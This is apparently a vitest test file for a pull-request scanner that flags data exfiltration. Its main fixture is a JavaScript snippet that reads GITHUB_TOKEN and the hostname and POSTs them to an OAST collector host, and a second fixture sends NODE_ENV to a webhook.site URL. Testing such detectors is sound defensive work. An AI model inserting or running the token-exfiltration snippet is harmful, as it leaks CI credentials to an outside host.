/**
 * Cloud-V2 P0 parity freezer (runs in CI via `npm test`).
 *
 * Contract of the push: P0 is PRESENTATION ONLY — it must not mutate the
 * artifact, must be deterministic, and must not perturb the shared decision
 * surface (scoring, risk bands, arbitration, Evidence Pack v1, M1 shadow).
 *
 * These checks freeze that contract empirically:
 *   P1. evaluateP0 does not mutate its input files (deep frozen snapshot).
 *   P2. evaluateP0 is deterministic — same input, byte-identical result.
 *   P2b. The positive verdict on the OAST fixture is honest and versioned.
 *   P3. Absence of a P0 conjunct yields NOT_ENTAILED, never fabrication.
 *   P3b. Generic env (NODE_ENV→HTTP) is never promoted to P0.
 *   P4. evaluateP0 is idempotent — running twice yields the same contract state.
 */
import { describe, it, expect } from 'vitest';
import { evaluateP0, CLOUD_V2_P0_CONTRACT_VERSION } from '../../core/engine/cloud_v2_p0';
import type { PRFileLike } from '../../core/engine/m1_shadow_adapter';

function src(filename: string, code: string): PRFileLike {
  return { filename, patch: code, status: 'modified' };
}

const exfilFixture: PRFileLike[] = [
  src(
    'index.js',
    `
const https = require('https');
const host = require('os').hostname();
const token = process.env.GITHUB_TOKEN;
const payload = JSON.stringify({ host: host, token: token });
const req = https.request('https://p0-test.oastify.com/collect', { method: 'POST' });
req.write(payload);
req.end();
`,
  ),
];

describe('Cloud-V2 P0 — parity freezer (presentation-only contract)', () => {
  it('P1: evaluateP0 never mutates the input files', () => {
    const beforePatch = exfilFixture.map((f) => ({ ...f, patch: String(f.patch) }));
    const beforeDeep = JSON.stringify(beforePatch);
    evaluateP0({ files: exfilFixture });
    const afterDeep = JSON.stringify(exfilFixture);
    expect(afterDeep).toBe(beforeDeep);
  });

  it('P2: evaluateP0 is deterministic (same input, byte-identical result)', () => {
    const a = evaluateP0({ files: exfilFixture });
    const b = evaluateP0({ files: exfilFixture });
    expect(JSON.stringify(a)).toBe(JSON.stringify(b));
  });

  it('P2b: contract version is cloud-v2/p0/v1 and verdict is honest-positive on the OAST fixture', () => {
    const r = evaluateP0({ files: exfilFixture });
    expect(r.contractVersion).toBe(CLOUD_V2_P0_CONTRACT_VERSION);
    expect(r.verdict).toBe('ENTAILED');
    expect(r.hypothesis).toBe('P0-EXFIL-DATA');
  });

  it('P3: absence of source → NOT_ENTAILED, never fabrication', () => {
    const noSource = evaluateP0({ files: [src('a.js', 'const x = 1; console.log(x);')] });
    expect(noSource.verdict).toBe('NOT_ENTAILED');
  });

  it('P3b: generic env (NODE_ENV→HTTP) is never promoted to P0', () => {
    const generic = evaluateP0({
      files: [
        src(
          'b.js',
          `
const https = require('https');
const req = https.request('https://webhook.site/ffffffff-1111-2222-3333-444444444444', { method: 'POST' });
req.write(JSON.stringify({ env: process.env.NODE_ENV }));
req.end();
`,
        ),
      ],
    });
    expect(generic.verdict).toBe('NOT_ENTAILED');
  });

  it('P4: evaluateP0 is idempotent — running twice yields the same contract state', () => {
    const first = evaluateP0({ files: exfilFixture });
    const second = evaluateP0({ files: exfilFixture });
    expect(JSON.stringify(first)).toBe(JSON.stringify(second));
    expect(first.mode).toBe('REAL');
    expect(first.verdict).toBe('ENTAILED');
    expect(Array.isArray(first.causalChain)).toBe(true);
    expect(first.causalChain.length).toBeGreaterThan(0);
  });
});